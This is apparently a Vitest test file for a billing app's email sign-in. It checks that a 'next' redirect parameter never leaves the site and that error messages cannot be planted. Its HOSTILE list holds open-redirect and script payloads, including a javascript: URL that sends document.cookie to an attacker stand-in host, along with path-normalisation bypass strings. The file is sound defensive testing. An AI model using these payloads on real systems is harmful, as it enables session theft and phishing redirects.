/**
 * Signing in: where the person is sent afterwards, and what the sign-in screen says.
 *
 *   safeNext()          the one check on `?next=`, used by the sign-in page, the form (twice) and /auth/callback
 *   /auth/callback      the link in the sign-in email lands here; it must only ever send the browser to this site, and
 *                       sends the sign-in screen a code (never a sentence) when the link does not work
 *   the sign-in page    hands the form a checked `next`, and only ever one of its own sentences as the error
 *   the form            what it says when asking for an email or checking a code goes wrong, and the code box
 */
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { beforeEach, describe, expect, it, vi } from "vitest";

const h = vi.hoisted(() => ({
  exchange: null as null | { name?: string; code?: string; status?: number; message: string },
  verify: null as null | { name?: string; code?: string; status?: number; message: string },
  calls: [] as string[],
}));
vi.mock("@/lib/supabase/server", () => ({
  supabaseServer: async () => ({
    auth: {
      exchangeCodeForSession: async (code: string) => {
        h.calls.push(`exchange ${code}`);
        return { data: {}, error: h.exchange };
      },
      verifyOtp: async (p: { token_hash: string; type: string }) => {
        h.calls.push(`verify ${p.type}`);
        return { data: {}, error: h.verify };
      },
    },
  }),
  supabaseAdmin: () => {
    throw new Error("there is no database in this test");
  },
  currentStaff: async () => {
    throw new Error("nobody is signed in in this test");
  },
}));

import { GET as authCallback } from "@/app/auth/callback/route";
import LoginPage from "@/app/login/page";
import { landingUrl, safeNext, signInCallbackUrl } from "@/lib/safeNext";
import {
  CODE_MAX_DIGITS,
  CODE_MIN_DIGITS,
  SIGN_IN_PROBLEMS,
  SIGN_IN_PROBLEM_FALLBACK,
  codeProblemText,
  isCodeShaped,
  linkProblem,
  sendProblemText,
  signInProblemText,
} from "@/lib/signInMessages";

const APP = "https://bills.test";

beforeEach(() => {
  h.exchange = null;
  h.verify = null;
  h.calls = [];
});

/** Every way the reviewers (and their challenger) found to make an address that a browser reads as another site. */
const HOSTILE = [
  "javascript:fetch('https://evil.example/?c='+encodeURIComponent(document.cookie))",
  "JaVaScRiPt:alert(1)",
  " javascript:alert(1)",
  "\tjavascript:alert(1)",
  "data:text/html,<script>alert(1)</script>",
  "vbscript:msgbox(1)",
  "@evil.example",
  "@evil.example/phish",
  ".evil.example",
  ".evil.example/",
  "//evil.example",
  "//evil.example/phish",
  "/\\evil.example",
  "\\\\evil.example",
  "\\/evil.example",
  "https://evil.example",
  "https:evil.example",
  "http://bills.test@evil.example/",
  "%2F%2Fevil.example",
  "%2f%2fevil.example",
  // the challenger's: each passes a "starts with one slash" test and comes out of the address parser as "//..."
  "/.//evil.example/phish",
  "/..//evil.example/phish",
  "/x/..//evil.example",
  "/%2e//evil.example",
  "/%2E//evil.example",
  "/%2e%2e//evil.example",
  "/./\\evil.example",
  "/\t/evil.example",
  "/\n/evil.example",
  "/\r\n/evil.example",
  "/ /evil.example",
  "/\u0000/evil.example",
  "/.\\.\\/evil.example",
  "/a/b/../../..//evil.example",
  "/././/evil.example",
];

/** Where a browser goes when it is sent to `value` from a page on the app (the sign-in page itself, say). */
const browserLandsOn = (value: string) => new URL(value, `${APP}/login?next=x`).origin;

// ---------------------------------------------------------------------------------------------------------------------
describe("safeNext", () => {
  it.each(HOSTILE)("never sends anyone off the site: %j", (value) => {
    const out = safeNext(value);
    expect(out.startsWith("/")).toBe(true);
    expect(out.startsWith("//")).toBe(false);
    expect(out).not.toMatch(/\\|[\u0000-\u001f]/);
    expect(browserLandsOn(out)).toBe(APP);
    expect(new URL(`${APP}${out}`).origin).toBe(APP); // as the callback used to build its redirect
    expect(new URL(out, APP).host).toBe("bills.test");
    expect(safeNext(out)).toBe(out);
  });

  it("gives the inbox for each of the challenger's addresses", () => {
    for (const value of ["/.//evil.example/phish", "/..//evil.example/phish", "/x/..//evil.example", "/%2e//evil.example", "/./\\evil.example", "/\t/evil.example"]) {
      expect(safeNext(value), JSON.stringify(value)).toBe("/");
    }
  });

  it("keeps a real page of the app, with its query and anchor", () => {
    expect(safeNext("/")).toBe("/");
    expect(safeNext("/bills/7b0c5a3e-52d1-4d0e-9a36-0c7f1e2d3a4b")).toBe("/bills/7b0c5a3e-52d1-4d0e-9a36-0c7f1e2d3a4b");
    expect(safeNext("/bills/x?tab=1")).toBe("/bills/x?tab=1");
    expect(safeNext("/settings?tab=staff#people")).toBe("/settings?tab=staff#people");
    expect(safeNext("/suppliers/80000001-1234567890")).toBe("/suppliers/80000001-1234567890");
    // tidied the way the browser would tidy it, but still the same page
    expect(safeNext("/bills/./x")).toBe("/bills/x");
    expect(safeNext("/a/../settings")).toBe("/settings");
    expect(safeNext("/%2F/evil.example")).toBe("/%2F/evil.example"); // an encoded slash is part of a name, not a slash
  });

  it("sends nobody to the app's API or sign-in addresses after signing in", () => {
    for (const value of ["/api/reckon/connect", "/api/bills", "/API/reckon/connect", "/auth/signout", "/auth/callback?next=//evil.example", "/x/../api/reckon/connect"]) {
      expect(safeNext(value), value).toBe("/");
    }
  });

  it("gives the inbox for anything that is not an address at all", () => {
    for (const value of [undefined, null, 42, {}, ["/bills"], "", "bills", "?next=/", "#top", `/${"a".repeat(2100)}`]) {
      expect(safeNext(value), JSON.stringify(value)).toBe("/");
    }
  });

  it("is idempotent and never leaves the site, for thousands of awkward addresses", () => {
    // seeded, so a failure can be run again
    let seed = 20261214;
    const random = () => ((seed = (seed * 1103515245 + 12345) % 2147483648) / 2147483648);
    const pieces = ["/", "//", "\\", ".", "..", "%2e", "%2E", "%2f", "%5c", "@", ":", "?", "#", "\t", "\n", " ", "x", "evil.example", "bills", "api", "auth", "javascript:", "%00", "　", "／", "?next=", "&", "="];
    for (let i = 0; i < 5000; i++) {
      let value = random() < 0.8 ? "/" : "";
      const n = 1 + Math.floor(random() * 8);
      for (let j = 0; j < n; j++) value += pieces[Math.floor(random() * pieces.length)];
      const out = safeNext(value);
      expect(safeNext(out), JSON.stringify(value)).toBe(out);
      expect(out.startsWith("/") && !out.startsWith("//") && !out.includes("\\"), JSON.stringify(value)).toBe(true);
      expect(browserLandsOn(out), JSON.stringify(value)).toBe(APP);
      expect(new URL(`${APP}${out}`).origin, JSON.stringify(value)).toBe(APP);
    }
  });
});

describe("the two addresses the sign-in form builds from next", () => {
  it("the link in the email always comes back to this site's /auth/callback, carrying only a checked next", () => {
    expect(signInCallbackUrl(APP, "/bills/x?tab=1")).toBe(`${APP}/auth/callback?next=%2Fbills%2Fx%3Ftab%3D1`);
    expect(signInCallbackUrl(APP, "/")).toBe(`${APP}/auth/callback`);
    for (const value of HOSTILE) {
      const url = new URL(signInCallbackUrl(APP, value));
      expect(url.origin + url.pathname).toBe(`${APP}/auth/callback`);
      expect(url.searchParams.get("next") ?? "/").toBe(safeNext(value));
    }
  });

  it("after the code is accepted the browser opens a full address on this site, whatever next holds", () => {
    expect(landingUrl(APP, "/bills/x?tab=1")).toBe(`${APP}/bills/x?tab=1`);
    for (const value of HOSTILE) {
      const url = new URL(landingUrl(APP, value));
      expect(url.origin, JSON.stringify(value)).toBe(APP);
      expect(url.protocol).toBe("https:");
    }
  });

  it("the form uses next only through those two, never on its own", () => {
    const source = readFileSync(join(__dirname, "..", "..", "src", "app", "login", "LoginForm.tsx"), "utf8");
    const code = source.replace(/\/\*[\s\S]*?\*\//g, "").replace(/\/\/.*$/gm, "");
    const uses = [...code.matchAll(/\bnext\b/g)].map((m) => code.slice(Math.max(0, m.index! - 40), m.index! + 10).replace(/\s+/g, " "));
    expect(uses).toHaveLength(4); // the prop, its type, and the two calls below
    expect(code).toContain("signInCallbackUrl(window.location.origin, next)");
    expect(code).toContain("landingUrl(window.location.origin, next)");
    expect(code).not.toMatch(/location\.href\s*=|location\.(assign|replace)\(\s*next\b/);
    // and it never asks the sign-in service to make a new sign-in: only people an admin added have one
    expect(code).toContain("shouldCreateUser: false");
    expect(code).not.toMatch(/shouldCreateUser:\s*true/);
  });
});

// ---------------------------------------------------------------------------------------------------------------------
describe("/auth/callback", () => {
  const land = async (query: string) => {
    const response = await authCallback(new Request(`${APP}/auth/callback${query}`));
    expect([302, 303, 307, 308]).toContain(response.status);
    return new URL(response.headers.get("location")!);
  };

  it("opens the page the person was after once the link's code is swapped for a session", async () => {
    const to = await land(`?code=one-time&next=${encodeURIComponent("/bills/x?tab=1")}`);
    expect(to.toString()).toBe(`${APP}/bills/x?tab=1`);
    expect(h.calls).toEqual(["exchange one-time"]);
    expect((await land("?code=one-time")).toString()).toBe(`${APP}/`);
  });

  it.each(HOSTILE)("stays on the site after a real sign-in, whatever next says: %j", async (next) => {
    const byCode = await land(`?code=one-time&next=${encodeURIComponent(next)}`);
    expect(byCode.origin).toBe(APP);
    expect(byCode.pathname + byCode.search + byCode.hash).toBe(safeNext(next));
    const byToken = await land(`?token_hash=abc&type=magiclink&next=${encodeURIComponent(next)}`);
    expect(byToken.origin).toBe(APP);
  });

  it("the reviewers' open redirect is closed: next=@evil.example lands on the app", async () => {
    for (const next of ["@evil.example", "@evil.example/phish", ".evil.example/"]) {
      const to = await authCallback(new Request(`https://gt-bills.vercel.app/auth/callback?code=ok&next=${encodeURIComponent(next)}`));
      const location = to.headers.get("location")!;
      expect(new URL(location).host).toBe("gt-bills.vercel.app");
      expect(location).toBe("https://gt-bills.vercel.app/");
    }
  });

  it("sends the sign-in screen a code, never the sign-in service's own words", async () => {
    const cases: Array<[string, () => void, string]> = [
      ["the link was opened in another browser", () => (h.exchange = { name: "AuthPKCECodeVerifierMissingError", code: "pkce_code_verifier_not_found", status: 400, message: "PKCE code verifier not found in storage." }), "other_device"],
      ["the link had been used", () => (h.exchange = { name: "AuthApiError", code: "flow_state_not_found", status: 404, message: "invalid flow state, no valid flow state found" }), "link_expired"],
      ["the link had run out", () => (h.exchange = { name: "AuthApiError", code: "flow_state_expired", status: 400, message: "flow state has expired" }), "link_expired"],
      ["something else", () => (h.exchange = { name: "AuthApiError", code: "unexpected_failure", status: 500, message: "Database error <b>granting</b> user" }), "link_failed"],
    ];
    for (const [what, arrange, code] of cases) {
      arrange();
      const to = await land("?code=one-time&next=%2Fsettings");
      expect(to.origin + to.pathname, what).toBe(`${APP}/login`);
      expect(to.searchParams.get("error"), what).toBe(code);
      expect([...to.searchParams.keys()], what).toEqual(["error"]);
    }
  });

  it("puts the sign-in service's refusal of the link itself into a code as well", async () => {
    const to = await land(`?error=access_denied&error_code=otp_expired&error_description=${encodeURIComponent("Email link is invalid or has expired")}`);
    expect(to.toString()).toBe(`${APP}/login?error=link_expired`);
    const other = await land(`?error=server_error&error_description=${encodeURIComponent("Call 03 9999 9999 to unlock your account")}`);
    expect(other.toString()).toBe(`${APP}/login?error=link_failed`);
    expect(h.calls).toEqual([]);
  });

  it("a token link that does not work, and a link with nothing in it, come back with codes too", async () => {
    h.verify = { name: "AuthApiError", code: "otp_expired", status: 403, message: "Email link is invalid or has expired" };
    expect((await land("?token_hash=abc&type=email")).toString()).toBe(`${APP}/login?error=link_expired`);
    h.verify = { name: "AuthApiError", code: "user_banned", status: 403, message: "User is banned" };
    expect((await land("?token_hash=abc&type=email")).toString()).toBe(`${APP}/login?error=not_active`);
    expect((await land("?token_hash=abc&type=recovery")).toString()).toBe(`${APP}/login?error=link_incomplete`);
    expect((await land("")).toString()).toBe(`${APP}/login?error=link_incomplete`);
  });

  it("every code it can send is one the sign-in screen knows", () => {
    const source = readFileSync(join(__dirname, "..", "..", "src", "app", "auth", "callback", "route.ts"), "utf8");
    for (const m of source.matchAll(/problem\("([a-z_]+)"\)/g)) expect(Object.keys(SIGN_IN_PROBLEMS)).toContain(m[1]);
    for (const e of [null, {}, { code: "otp_expired" }, { code: "anything" }, { name: "AuthPKCECodeVerifierMissingError" }, { code: "user_banned" }]) {
      expect(Object.keys(SIGN_IN_PROBLEMS)).toContain(linkProblem(e));
    }
  });
});

// ---------------------------------------------------------------------------------------------------------------------
describe("the sign-in page", () => {
  /** The props the page hands the sign-in form. */
  async function formProps(search: Record<string, string | string[] | undefined>): Promise<{ next: string; urlError: string | null }> {
    const tree = await LoginPage({ searchParams: Promise.resolve(search) });
    const find = (node: unknown): { next: string; urlError: string | null } | null => {
      if (!node || typeof node !== "object") return null;
      if (Array.isArray(node)) {
        for (const child of node) {
          const found = find(child);
          if (found) return found;
        }
        return null;
      }
      const props = (node as { props?: Record<string, unknown> }).props;
      if (props && "next" in props && "urlError" in props) return props as { next: string; urlError: string | null };
      return find(props?.children);
    };
    const found = find(tree);
    if (!found) throw new Error("the sign-in form was not on the page");
    return found;
  }

  it.each(HOSTILE)("never hands the form a next that leaves the site: %j", async (next) => {
    const { next: given } = await formProps({ next });
    expect(given).toBe(safeNext(next));
    expect(browserLandsOn(given)).toBe(APP);
  });

  it("hands the form the page the person was after", async () => {
    expect((await formProps({ next: "/bills/x" })).next).toBe("/bills/x");
    expect((await formProps({ next: ["/settings", "//evil.example"] })).next).toBe("/settings");
    expect((await formProps({})).next).toBe("/");
  });

  it("never shows words someone put in the address, only its own sentences", async () => {
    const planted = "Your account is locked. Call Reckon support on 03 9999 9999 to unlock it.";
    expect((await formProps({ error: planted })).urlError).toBe(SIGN_IN_PROBLEM_FALLBACK);
    expect((await formProps({ error: "<b>hello</b>" })).urlError).toBe(SIGN_IN_PROBLEM_FALLBACK);
    expect((await formProps({ error: "toString" })).urlError).toBe(SIGN_IN_PROBLEM_FALLBACK);
    expect((await formProps({ error: "__proto__" })).urlError).toBe(SIGN_IN_PROBLEM_FALLBACK);
    for (const [code, sentence] of Object.entries(SIGN_IN_PROBLEMS)) expect((await formProps({ error: code })).urlError).toBe(sentence);
    expect((await formProps({})).urlError).toBeNull();
    expect((await formProps({ error: "" })).urlError).toBeNull();
    expect(signInProblemText(undefined)).toBeNull();
  });
});

// ---------------------------------------------------------------------------------------------------------------------
describe("what the sign-in form says", () => {
  const sentences = [...Object.values(SIGN_IN_PROBLEMS), SIGN_IN_PROBLEM_FALLBACK];

  it("an address that is not on the staff list is told so in plain words", () => {
    // what Supabase answers when sign-ups are off and the address has no sign-in
    const said = sendProblemText({ name: "AuthApiError", code: "otp_disabled", status: 422, message: "Signups not allowed for otp" });
    expect(said).toBe("That email address is not on the G&T staff list. Ask John to add you, then try again.");
    expect(sendProblemText({ name: "AuthApiError", code: "signup_disabled", status: 422, message: "Signups not allowed for this instance" })).toBe(said);
  });

  it("puts every other refusal into words of its own, never the service's", () => {
    const cases = [
      { code: "user_banned", status: 403, message: "User is banned" },
      { code: "over_email_send_rate_limit", status: 429, message: "email rate limit exceeded" },
      { code: "email_address_not_authorized", status: 400, message: "Email address not authorized" },
      { code: "email_address_invalid", status: 400, message: "Email address is invalid" },
      { name: "AuthRetryableFetchError", status: 0, message: "Failed to fetch" },
      { code: "something_new", status: 500, message: "Database error saving new user" },
    ];
    for (const e of cases) {
      for (const said of [sendProblemText(e), codeProblemText(e)]) {
        expect(said).not.toContain(e.message);
        expect(said).toMatch(/^[A-Z][^<>]*[.]$/);
      }
    }
    expect(codeProblemText({ code: "otp_expired", status: 403, message: "Token has expired or is invalid" })).toMatch(/That code did not work/);
    expect(codeProblemText({ code: "user_banned" })).toBe(SIGN_IN_PROBLEMS.not_active);
    for (const s of sentences) expect(s).toMatch(/^[A-Z][^<>]*[.]$/);
  });

  it("the code box takes any code length the sign-in service can be set to (6 to 10 digits)", () => {
    expect([CODE_MIN_DIGITS, CODE_MAX_DIGITS]).toEqual([6, 10]);
    for (const ok of ["123456", "1234567", "12345678", "1234567890"]) expect(isCodeShaped(ok), ok).toBe(true);
    for (const bad of ["", "12345", "12345678901", "12345a", " 123456", "１２３４５６"]) expect(isCodeShaped(bad), bad).toBe(false);
    const source = readFileSync(join(__dirname, "..", "..", "src", "app", "login", "LoginForm.tsx"), "utf8");
    expect(source).toContain("maxLength={CODE_MAX_DIGITS}");
    expect(source).toContain("disabled={busy || !isCodeShaped(code)}");
    expect(source).not.toMatch(/maxLength=\{6\}|code\.length !== 6|"\[0-9\]\{6\}"/);
  });
});
